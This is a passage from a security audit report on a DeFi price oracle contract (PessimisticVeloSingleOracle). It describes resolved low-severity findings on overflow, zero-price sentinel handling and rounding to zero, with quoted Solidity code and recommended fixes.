    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `_getAdjustedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-453](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L453)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = FixedPointMathLib.sqrt(reserve0 * reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      fairReservesPricing = (2 * p * k) / (1e8 * poolContract.totalSupply());
    }
  }
```
</details>

  - `_getFairReservesPricing()`
  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:482-505](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L482-L505)

</summary>

```solidity
  function _calculate_stable_lp_token_price(
    uint256 total_supply,
    uint256 price0,
    uint256 price1,
    uint256 reserve0,
    uint256 reserve1,
    uint256 priceDecimals
  ) internal pure returns (uint256) {
    uint256 k = _getK(reserve0, reserve1);
    // fair_reserves = ( (k * (price0 ** 3) * (price1 ** 3)) )^(1/4) / ((price0 ** 2) + (price1 ** 2));
    price0 *= 1e18 / (10 ** priceDecimals); // convert to 18 dec
    price1 *= 1e18 / (10 ** priceDecimals);
    uint256 a = FixedPointMathLib.rpow(price0, 3, 1e18); // keep same decimals as chainlink
    uint256 b = FixedPointMathLib.rpow(price1, 3, 1e18);
    uint256 c = FixedPointMathLib.rpow(price0, 2, 1e18);
    uint256 d = FixedPointMathLib.rpow(price1, 2, 1e18);

    uint256 fair = FixedPointMathLib.mulDivDownFullPrecision(k, FixedPointMathLib.mulWadDown(a, b), c + d);

    // each sqrt divides the num decimals by 2. So need to replenish the decimals midway through with another 1e18
    uint256 frth_fair = FixedPointMathLib.sqrt(FixedPointMathLib.sqrt(fair * 1e18) * 1e18); // number of decimals is 18

    return 2 * ((frth_fair * (10 ** priceDecimals)) / total_supply); // converts to chainlink decimals
  }
```
</details>

  - `_calculate_stable_lp_token_price()`

<details>
<summary>

[src/libraries/FixedPointMathLib.sol:36-45](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L36-L45), [src/libraries/FixedPointMathLib.sol:59-98](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L59-L98), [src/libraries/FixedPointMathLib.sol:100-175](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L100-L175)

</summary>

```solidity
  function mulDivDown(uint256 x, uint256 y, uint256 denominator) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      // Equivalent to require(denominator != 0 && (y == 0 || x <= type(uint256).max / y))
      if iszero(mul(denominator, iszero(mul(y, gt(x, div(MAX_UINT256, y)))))) { revert(0, 0) }

      // Divide x * y by the denominator.
      z := div(mul(x, y), denominator)
    }
  }

... [lines 46-58 truncated]

  /// @notice Calculates floor(x * y / denominator) with full precision.
  /// @dev Adapted from Uniswap V3 FullMath.mulDiv.
  function mulDivDownFullPrecision(uint256 x, uint256 y, uint256 denominator) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      let mm := mulmod(x, y, not(0))
      let prod0 := mul(x, y)
      let prod1 := sub(sub(mm, prod0), lt(mm, prod0))

      switch prod1
      case 0 {
        if iszero(denominator) { revert(0, 0) }
        z := div(prod0, denominator)
      }
      default {
        if iszero(gt(denominator, prod1)) { revert(0, 0) }

        let remainder := mulmod(x, y, denominator)
        prod1 := sub(prod1, gt(remainder, prod0))
        prod0 := sub(prod0, remainder)

        let twos := and(denominator, sub(0, denominator))
        denominator := div(denominator, twos)
        prod0 := div(prod0, twos)

        twos := add(div(sub(0, twos), twos), 1)
        prod0 := or(prod0, mul(prod1, twos))

        let inverse := xor(mul(3, denominator), 2)
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))

        z := mul(prod0, inverse)
      }
    }
  }

... [lines 99-99 truncated]

  function rpow(uint256 x, uint256 n, uint256 scalar) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      switch x
      case 0 {
        switch n
        case 0 {
          // 0 ** 0 = 1
          z := scalar
        }
        default {
          // 0 ** n = 0
          z := 0
        }
      }
      default {
        switch mod(n, 2)
        case 0 {
          // If n is even, store scalar in z for now.
          z := scalar
        }
        default {
          // If n is odd, store x in z for now.
          z := x
        }

        // Shifting right by 1 is like dividing by 2.
        let half := shr(1, scalar)

        for {
          // Shift n right by 1 before looping to halve it.
          n := shr(1, n)
        } n {
          // Shift n right by 1 each iteration to halve it.
          n := shr(1, n)
        } {
          // Revert immediately if x ** 2 would overflow.
          // Equivalent to iszero(eq(div(xx, x), x)) here.
          if shr(128, x) { revert(0, 0) }

          // Store x squared.
          let xx := mul(x, x)

          // Round to the nearest number.
          let xxRound := add(xx, half)

          // Revert if xx + half overflowed.
          if lt(xxRound, xx) { revert(0, 0) }

          // Set x to scaled xxRound.
          x := div(xxRound, scalar)

          // If n is even:
          if mod(n, 2) {
            // Compute z * x.
            let zx := mul(z, x)

            // If z * x overflowed:
            if iszero(eq(div(zx, x), z)) {
              // Revert if x is non-zero.
              if iszero(iszero(x)) { revert(0, 0) }
            }

            // Round to the nearest number.
            let zxRound := add(zx, half)

            // Revert if zx + half overflowed.
            if lt(zxRound, zx) { revert(0, 0) }

            // Return properly scaled zxRound.
            z := div(zxRound, scalar)
          }
        }
      }
    }
  }
```
</details>

  - `mulDivDown()`
  - `mulDivDownFullPrecision()`
  - `rpow()`

### Recommendation
Add explicit sanity bounds when using TWAP-derived prices: require that `getTwapPrice()` returns a value greater than zero before computing the derived token price, and cap derived token prices at a conservative maximum to prevent overflow in downstream arithmetic. For stable collateral pools, consider enforcing minimum liquidity or reserve-ratio constraints, or requiring both tokens to have Chainlink feeds when feasible.

Refactor `_calculate_stable_lp_token_price()` to avoid overflowing intermediates by applying roots or scaling adjustments earlier in the computation, and ensure that operations like `fair * 1e18` check for multiplication overflow before execution. If fair-reserve calculation encounters invalid or out-of-bounds inputs, return a deliberately conservative bounded price or record a status flag that allows fallback pricing logic, rather than letting arithmetic reverts prevent daily update counters from being incremented. These changes preserve pessimistic pricing availability even when TWAP data is temporarily unreliable.

<a id="l-03-stable-lp-pricing-can-overflow-at-large-valid-reserve-sizes"></a>

## <span style="color:#3b82f6; font-weight:700;">L-03</span> Stable LP pricing can overflow at large valid reserve sizes

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The stable-pool LP pricing implementation in the Velodrome oracle computes fourth-power-scale arithmetic on 18-decimal-normalized reserves before dividing by total supply. When pool reserves grow sufficiently large, intermediate calculations overflow and revert, preventing price updates and current price queries even though the final per-LP price would remain representable.

### Description
The oracle normalizes both stable-pool reserves to 18 decimals and evaluates the invariant formula `x³·y + y³·x = k` before scaling by LP total supply. In `_calculate_stable_lp_token_price()`, the implementation calls `_getK()`, which computes `rpow(reserve, 3)` and then `mulWadDown(reserve³, otherReserve)` for each side. These checked multiplications materialize fourth-power-scale products at full reserve magnitude. Additionally, the subsequent fourth-root preparation directly evaluates `fair * 1e18` in checked arithmetic. No constructor or runtime bound prevents these operations from overflowing.

When `_getFairReservesPricing()` is invoked for a stable pool, either through `updatePrice()` or a current-price query via `getCurrentPoolPrice(false)`, the path calls `_calculate_stable_lp_token_price()`. If the pool's reserves have grown large enough, `_getK()` or the `fair * 1e18` step reverts. For equal 18-decimal-normalized reserves, `_getK()` overflows above approximately 18.4 billion tokens per side, and the later square-root preparation overflows when `reserve_size * token_USD_price` exceeds roughly 18.4 billion per side. Proportional liquidity growth can trigger the overflow even when the final LP unit price remains ordinary after division by `totalSupply`.

The revert blocks the approved operator from recording new daily lows and prevents any consumer from obtaining fresh current LP or vault prices for the affected collateral. Existing pessimistic prices continue to function only while a recent update window exists; once that expires, downstream relayers calling `getCurrentPoolPrice(true)` also lose access to a fresh price. The issue persists as long as the pool reserves remain in the overflowing range and can occur through legitimate pool growth or adversarial liquidity addition.

### Impact Explanation
When a configured stable Velodrome pool enters the overflowing reserve or price range, `_getFairReservesPricing()` reverts. This immediately disables current LP and vault price paths and prevents approved operators from recording new daily lows through `updatePrice()`. Existing pessimistic prices continue to work only while a today/yesterday update exists; after the recent-update window expires, downstream relayers using `getCurrentPoolPrice(true)` can no longer obtain a fresh price for that collateral. The impact is localized to the affected LP or vault collateral and represents an availability or stale-pricing issue rather than direct asset theft.

### Likelihood Explanation
The required reserves are very large for ordinary pools. For stablecoin pools, the overflow threshold is roughly tens of billions of dollars in liquidity; for ETH-like stable pools, it is millions of ETH. The path becomes plausible only for unusual low-priced, high-supply stable pools with Chainlink coverage, which is not evidenced as a live deployment in the provided context.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-445](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L445)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:482-504](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L482-L504)

</summary>

```solidity
  function _calculate_stable_lp_token_price(
    uint256 total_supply,
    uint256 price0,
    uint256 price1,
    uint256 reserve0,
    uint256 reserve1,
    uint256 priceDecimals
  ) internal pure returns (uint256) {
    uint256 k = _getK(reserve0, reserve1);
    // fair_reserves = ( (k * (price0 ** 3) * (price1 ** 3)) )^(1/4) / ((price0 ** 2) + (price1 ** 2));
    price0 *= 1e18 / (10 ** priceDecimals); // convert to 18 dec
    price1 *= 1e18 / (10 ** priceDecimals);
    uint256 a = FixedPointMathLib.rpow(price0, 3, 1e18); // keep same decimals as chainlink
    uint256 b = FixedPointMathLib.rpow(price1, 3, 1e18);
    uint256 c = FixedPointMathLib.rpow(price0, 2, 1e18);
    uint256 d = FixedPointMathLib.rpow(price1, 2, 1e18);

    uint256 fair = FixedPointMathLib.mulDivDownFullPrecision(k, FixedPointMathLib.mulWadDown(a, b), c + d);

    // each sqrt divides the num decimals by 2. So need to replenish the decimals midway through with another 1e18
    uint256 frth_fair = FixedPointMathLib.sqrt(FixedPointMathLib.sqrt(fair * 1e18) * 1e18); // number of decimals is 18

    return 2 * ((frth_fair * (10 ** priceDecimals)) / total_supply); // converts to chainlink decimals
```
</details>

  - `_calculate_stable_lp_token_price()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:507-514](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L507-L514)

</summary>

```solidity
  function _getK(uint256 x, uint256 y) internal pure returns (uint256) {
    //x, n, scalar
    uint256 x_cubed = FixedPointMathLib.rpow(x, 3, 1e18);
    uint256 newX = FixedPointMathLib.mulWadDown(x_cubed, y);
    uint256 y_cubed = FixedPointMathLib.rpow(y, 3, 1e18);
    uint256 newY = FixedPointMathLib.mulWadDown(y_cubed, x);

    return newX + newY; // 18 decimals
```
</details>

  - `_getK()`

<details>
<summary>

[src/libraries/FixedPointMathLib.sol:100-175](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L100-L175)

</summary>

```solidity
  function rpow(uint256 x, uint256 n, uint256 scalar) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      switch x
      case 0 {
        switch n
        case 0 {
          // 0 ** 0 = 1
          z := scalar
        }
        default {
          // 0 ** n = 0
          z := 0
        }
      }
      default {
        switch mod(n, 2)
        case 0 {
          // If n is even, store scalar in z for now.
          z := scalar
        }
        default {
          // If n is odd, store x in z for now.
          z := x
        }

        // Shifting right by 1 is like dividing by 2.
        let half := shr(1, scalar)

        for {
          // Shift n right by 1 before looping to halve it.
          n := shr(1, n)
        } n {
          // Shift n right by 1 each iteration to halve it.
          n := shr(1, n)
        } {
          // Revert immediately if x ** 2 would overflow.
          // Equivalent to iszero(eq(div(xx, x), x)) here.
          if shr(128, x) { revert(0, 0) }

          // Store x squared.
          let xx := mul(x, x)

          // Round to the nearest number.
          let xxRound := add(xx, half)

          // Revert if xx + half overflowed.
          if lt(xxRound, xx) { revert(0, 0) }

          // Set x to scaled xxRound.
          x := div(xxRound, scalar)

          // If n is even:
          if mod(n, 2) {
            // Compute z * x.
            let zx := mul(z, x)

            // If z * x overflowed:
            if iszero(eq(div(zx, x), z)) {
              // Revert if x is non-zero.
              if iszero(iszero(x)) { revert(0, 0) }
            }

            // Round to the nearest number.
            let zxRound := add(zx, half)

            // Revert if zx + half overflowed.
            if lt(zxRound, zx) { revert(0, 0) }

            // Return properly scaled zxRound.
            z := div(zxRound, scalar)
          }
        }
      }
    }
  }
```
</details>

  - `rpow()`

<details>
<summary>

[src/libraries/FixedPointMathLib.sol:59-98](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L59-L98)

</summary>

```solidity
  /// @notice Calculates floor(x * y / denominator) with full precision.
  /// @dev Adapted from Uniswap V3 FullMath.mulDiv.
  function mulDivDownFullPrecision(uint256 x, uint256 y, uint256 denominator) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      let mm := mulmod(x, y, not(0))
      let prod0 := mul(x, y)
      let prod1 := sub(sub(mm, prod0), lt(mm, prod0))

      switch prod1
      case 0 {
        if iszero(denominator) { revert(0, 0) }
        z := div(prod0, denominator)
      }
      default {
        if iszero(gt(denominator, prod1)) { revert(0, 0) }

        let remainder := mulmod(x, y, denominator)
        prod1 := sub(prod1, gt(remainder, prod0))
        prod0 := sub(prod0, remainder)

        let twos := and(denominator, sub(0, denominator))
        denominator := div(denominator, twos)
        prod0 := div(prod0, twos)

        twos := add(div(sub(0, twos), twos), 1)
        prod0 := or(prod0, mul(prod1, twos))

        let inverse := xor(mul(3, denominator), 2)
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))
        inverse := mul(inverse, sub(2, mul(denominator, inverse)))

        z := mul(prod0, inverse)
      }
    }
  }
```
</details>

  - `mulDivDownFullPrecision()`

### Recommendation
Rework the stable fair-reserve calculation to avoid materializing fourth-power reserve or price intermediates at full scale. Consider rescaling reserves before computing `k` and compensating after the fourth root, rearranging the formula to divide or take roots earlier, or using a bounded 512-bit root implementation. Additionally, add explicit deployment and runtime bounds that reject unsupported reserve and price ranges with a clear error before the oracle is used for collateral. This ensures proportional reserve growth does not cause oracle unavailability when the resulting LP price itself fits within `uint256`.

<a id="l-04-recorded-zero-daily-lows-can-be-overwritten-or-ignored"></a>

## <span style="color:#3b82f6; font-weight:700;">L-04</span> Recorded zero daily lows can be overwritten or ignored

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The oracle uses `dailyLow[day] == 0` as a sentinel for both "no price recorded" and a valid zero price observation. When a fair-reserve LP price of exactly zero is recorded, later logic can overwrite it on the same day or ignore it when calculating the multi-day minimum, returning a positive adjusted price even though the observed low within the lookback window was zero.

### Description
The pessimistic price oracle records the daily low LP price in `_updatePrice()` at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:380-393` and calculates a two-day or optional three-day minimum in `_getAdjustedPrice()` at lines 401-428. The implementation increments `dailyUpdates[day]` to track whether a day has observations, then stores the low price in `dailyLow[day]`. When `_getFairReservesPricing(pool)` returns zero, that zero is written to `dailyLow[day]` and `dailyUpdates[day]` is incremented, confirming a valid observation occurred.

However, the update logic in `_updatePrice()` checks `todaysLow == 0 || currentPrice < todaysLow` to determine whether to overwrite the stored low. A recorded zero low satisfies `todaysLow == 0`, so any subsequent positive update on the same day replaces the zero. Similarly, `_getAdjustedPrice()` only considers a previous day's low when `yesterdaysLow > 0` or `dayBeforeYesterdaysLow > 0`, meaning a zero low from a prior day is excluded from the minimum calculation even though `dailyUpdates` proves that day had valid data.

The code already maintains `dailyUpdates[day]` as a separate counter of observations per day but does not consult it to distinguish "no data" from "observed zero." As a result, the multi-day lookback can return a positive price when the true recorded minimum is zero, violating the intended pessimistic pricing model.

### Impact Explanation
If a zero fair-reserve LP price is recorded, the oracle's two-day or three-day pessimistic window can later report a positive price despite the observed minimum being zero. Collateral systems that rely on the pessimistic price for borrowing power or liquidation thresholds may grant borrow capacity or defer liquidation when the oracle's own low-price model says the collateral should be valued at zero. The bug is confined to the oracle's output; downstream borrowing or liquidation effects depend on external consumers using pessimistic pricing as a collateral-safety input.

### Likelihood Explanation
Only approved operators can record daily lows via `updatePrice()`, and an exact-zero fair-reserve price is uncommon for a meaningful LP. Chainlink feeds are rejected when non-positive, but zero can still result from zero or tiny reserves, sub-precision fair value rounding, or a single-feed TWAP-derived token price flooring to zero. Achieving this condition under realistic liquidity is highly constrained.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:380-393](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L380-L393)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
```
</details>

  - `_updatePrice()`
  - `dailyLow`
  - `dailyUpdates`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:401-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L401-L428)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `_getAdjustedPrice()`
  - `useThreeDayLow`

### Recommendation
Replace the `dailyLow[day] == 0` sentinel with a check of `dailyUpdates[day]` to distinguish missing data from a recorded zero. In `_updatePrice()`, determine whether this is the first update for the day by checking whether `dailyUpdates[day]` was previously zero, then set `dailyLow[day]` only on the first update or when `currentPrice < todaysLow`:

```solidity
function _updatePrice() internal {
    uint256 currentPrice = _getFairReservesPricing(pool);
    uint256 day = currentDay();
    
    // Check if this is the first update today before incrementing
    bool isFirstUpdate = (dailyUpdates[day] == 0);
    dailyUpdates[day] += 1;

    uint256 todaysLow = dailyLow[day];
    // Only set low if first update or currentPrice is lower
    if (isFirstUpdate || currentPrice < todaysLow) {
        dailyLow[day] = currentPrice;
        emit RecordDailyLow(currentPrice);
    }
}
```

In `_getAdjustedPrice()`, include a prior day's low whenever `dailyUpdates[priorDay] > 0`, even when `dailyLow[priorDay]` is zero:

```diff
  // calculate price based on two-day low
- adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;
+ adjustedPrice = (dailyUpdates[day - 1] > 0 && todaysLow > yesterdaysLow) ? yesterdaysLow : todaysLow;

  // if using three-day low, compare again
  if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
-     adjustedPrice = adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 
-                     ? dayBeforeYesterdaysLow : adjustedPrice;
+     adjustedPrice = (dailyUpdates[day - 2] > 0 && adjustedPrice > dayBeforeYesterdaysLow)
+                     ? dayBeforeYesterdaysLow : adjustedPrice;
  }
```

This approach preserves valid zero lows while still handling genuinely missing days where no operator update occurred.

<a id="l-05-stable-lp-oracle-price-can-round-to-zero-for-sub-millidollar-assets"></a>

## <span style="color:#3b82f6; font-weight:700;">L-05</span> Stable LP oracle price can round to zero for sub-millidollar assets

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The stable LP pricing function in the Velodrome oracle can report a zero price for pools with otherwise valid reserves and total supply when the geometric mean of underlying token prices falls below approximately $0.001. This arithmetic underflow can cause collateral systems to treat valuable LP positions as worthless, leading to unfair liquidations or denial of service for affected borrowers.

### Description
The `_calculate_stable_lp_token_price()` function at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:482-505` implements a fair-reserves pricing formula for stable Velodrome pools. The formula requires computing the fourth root of `k * (price0^3) * (price1^3)`, where prices are scaled to 18 decimals. The implementation cubes each price using `rpow(price, 3, 1e18)`, producing values `a` and `b`, then multiplies them with `FixedPointMathLib.mulWadDown(a, b)`.

The `mulWadDown` operation performs `(a * b) / 1e18` and floors the result. When the geometric mean of the two token prices is below roughly `1e15` (corresponding to $0.001 with 18-decimal scaling), the product `a * b` becomes less than `1e18`, causing `mulWadDown` to return zero. This zero propagates through the subsequent calculation: `mulDivDownFullPrecision(k, 0, c + d)` returns zero regardless of the reserve-derived constant `k`, both square roots of zero remain zero, and the final LP price becomes zero even though reserves and total supply are nonzero.

The pricing path is reached through public view functions `getCurrentPoolPrice(false)` and operator-callable `updatePrice()`, which invoke `_getFairReservesPricing()` for stable pools. Token prices come from `getTokenPrices()`, which returns either two Chainlink oracle prices or one Chainlink price paired with a Velodrome TWAP-derived price. For dual-feed pools, crossing the threshold depends on actual market prices reported by Chainlink. For single-feed pools, the derived price incorporates the Velodrome TWAP, which can be influenced by pool reserve imbalances sustained over the observation window, though the degree of control is constrained by pool liquidity and time-weighted averaging.

There is no minimum-price validation, zero-result guard, or constructor restriction preventing deployment for low-priced stable pools. Once a zero price is stored via `updatePrice()`, it can persist as the pessimistic daily low, amplifying the impact over the affected pricing window.

### Impact Explanation
When the oracle reports a zero LP price for a stable pool with real reserve value, downstream collateral consumers such as lending protocols or vault systems can value affected LP or vault-share collateral as worthless. Borrowers holding such collateral may become immediately liquidatable despite their positions having genuine backing, and vault-share holders may be unable to borrow against otherwise valid assets. Because the oracle feeds SAFE health checks and liquidation decisions, the pricing error directly undermines protocol fairness and can cause unwarranted loss of collateral.

### Likelihood Explanation
The issue is reachable through standard oracle reads and operator maintenance calls, but triggering it requires deploying the oracle for a stable Velodrome pool whose token-price geometric mean sits below $0.001. Common stable pools backed by USD or ETH-correlated assets trade far above this threshold. For dual-feed configurations, both Chainlink prices must report genuine sub-millidollar values, which is outside attacker control. For single-feed configurations, manipulating the Velodrome TWAP to the required extreme is constrained by liquidity and the time-weighted observation window.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:482-505](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L482-L505)

</summary>

```solidity
  function _calculate_stable_lp_token_price(
    uint256 total_supply,
    uint256 price0,
    uint256 price1,
    uint256 reserve0,
    uint256 reserve1,
    uint256 priceDecimals
  ) internal pure returns (uint256) {
    uint256 k = _getK(reserve0, reserve1);
    // fair_reserves = ( (k * (price0 ** 3) * (price1 ** 3)) )^(1/4) / ((price0 ** 2) + (price1 ** 2));
    price0 *= 1e18 / (10 ** priceDecimals); // convert to 18 dec
    price1 *= 1e18 / (10 ** priceDecimals);
    uint256 a = FixedPointMathLib.rpow(price0, 3, 1e18); // keep same decimals as chainlink
    uint256 b = FixedPointMathLib.rpow(price1, 3, 1e18);
    uint256 c = FixedPointMathLib.rpow(price0, 2, 1e18);
    uint256 d = FixedPointMathLib.rpow(price1, 2, 1e18);

    uint256 fair = FixedPointMathLib.mulDivDownFullPrecision(k, FixedPointMathLib.mulWadDown(a, b), c + d);

    // each sqrt divides the num decimals by 2. So need to replenish the decimals midway through with another 1e18
    uint256 frth_fair = FixedPointMathLib.sqrt(FixedPointMathLib.sqrt(fair * 1e18) * 1e18); // number of decimals is 18

    return 2 * ((frth_fair * (10 ** priceDecimals)) / total_supply); // converts to chainlink decimals
  }
```
</details>

  - `_calculate_stable_lp_token_price()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-445](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L445)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-362](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L349-L362)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
